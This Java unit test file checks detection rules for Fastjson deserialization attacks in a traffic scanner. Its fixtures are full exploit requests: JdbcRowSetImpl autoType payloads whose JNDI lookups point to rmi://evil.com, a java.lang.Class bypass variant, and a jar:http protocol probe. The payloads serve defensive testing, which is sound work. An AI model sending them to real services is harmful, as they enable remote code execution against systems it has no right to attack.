package com.intertraveler.respcheck;

import org.junit.jupiter.api.Test;

import java.util.List;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertTrue;

/**
 * {@code rules/fastjson.yaml} 的规则测试：Fastjson 反序列化相关规则。
 *
 * <p>用例里的报文取自 vulhub fastjson 环境的复现请求，因此命中行为与真实攻击流量一致。
 */
class FastjsonRuleTest {

    private static final String[] RULE_IDS = {
            "RC-FASTJSON-AUTOTYPE-JNDI",
            "RC-FASTJSON-AUTOTYPE-BYPASS",
            "RC-FASTJSON-JAR-PROTOCOL",
            "RC-FASTJSON-JNDI-DATASOURCE",
    };

    @Test
    void matchesFastjsonAutoTypeJdbcRowSet() {
        String request = "POST / HTTP/1.1\r\nHost: your-ip:8090\r\nContent-Type: application/json\r\n\r\n"
                + "{\"b\":{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\","
                + "\"dataSourceName\":\"rmi://evil.com:9999/TouchFile\",\"autoCommit\":true}}";

        ScanResult result = RespCheck.scan(request, null);

        List<Finding> findings = TestSupport.findingsOf(result, "RC-FASTJSON-AUTOTYPE-JNDI");
        assertEquals(1, findings.size());
        assertEquals("request.body", findings.get(0).getTargets().get(0));
        assertTrue(findings.get(0).getMatch().contains("JdbcRowSetImpl"));
    }

    @Test
    void matchesFastjsonAutoTypeClassWrapper() {
        String request = "POST / HTTP/1.1\r\nHost: your-ip:8090\r\nContent-Type: application/json\r\n\r\n"
                + "{\"a\":{\"@type\":\"java.lang.Class\",\"val\":\"com.sun.rowset.JdbcRowSetImpl\"},"
                + "\"b\":{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"rmi://evil.com:9999/Exploit\"}}";

        ScanResult result = RespCheck.scan(request, null);

        List<Finding> findings = TestSupport.findingsOf(result, "RC-FASTJSON-AUTOTYPE-BYPASS");
        assertEquals(1, findings.size());
        assertEquals("request.body", findings.get(0).getTargets().get(0));
    }

    @Test
    void matchesFastjsonJarProtocol() {
        String request = "POST / HTTP/1.1\r\nHost: your-ip:8090\r\nContent-Type: application/json\r\n\r\n"
                + "{\"@type\":\"jar:http://2130706433:8000/probe!/POC\"}";

        ScanResult result = RespCheck.scan(request, null);

        assertEquals(1, TestSupport.findingsOf(result, "RC-FASTJSON-JAR-PROTOCOL").size());
    }

    @Test
    void matchesFastjsonJndiDataSource() {
        String request = "POST / HTTP/1.1\r\nContent-Type: application/json\r\n\r\n"
                + "{\"dataSourceName\":\"rmi://evil.com:9999/TouchFile\"}";

        ScanResult result = RespCheck.scan(request, null);

        assertEquals(1, TestSupport.findingsOf(result, "RC-FASTJSON-JNDI-DATASOURCE").size());
    }

    @Test
    void doesNotMatchPlainJsonRequest() {
        String request = "POST / HTTP/1.1\r\nContent-Type: application/json\r\n\r\n{\"name\":\"hello\",\"age\":20}";

        ScanResult result = RespCheck.scan(request, null);

        assertTrue(TestSupport.findingsOf(result, "RC-FASTJSON-AUTOTYPE-JNDI").isEmpty());
        assertTrue(TestSupport.findingsOf(result, "RC-FASTJSON-AUTOTYPE-BYPASS").isEmpty());
        assertTrue(TestSupport.findingsOf(result, "RC-FASTJSON-JAR-PROTOCOL").isEmpty());
        assertTrue(TestSupport.findingsOf(result, "RC-FASTJSON-JNDI-DATASOURCE").isEmpty());
    }

    /** 误报回归。 */

    @Test
    void ordinaryTrafficTriggersNoRule() {
        ScanResult result = TestSupport.scanOrdinaryTraffic();

        TestSupport.assertNoneMatched(result, RULE_IDS);
    }

    /** 元数据。 */

    @Test
    void everyRuleCarriesProductTagAndDescription() {
        TestSupport.assertProductMetadataPresent(RULE_IDS);
    }
}
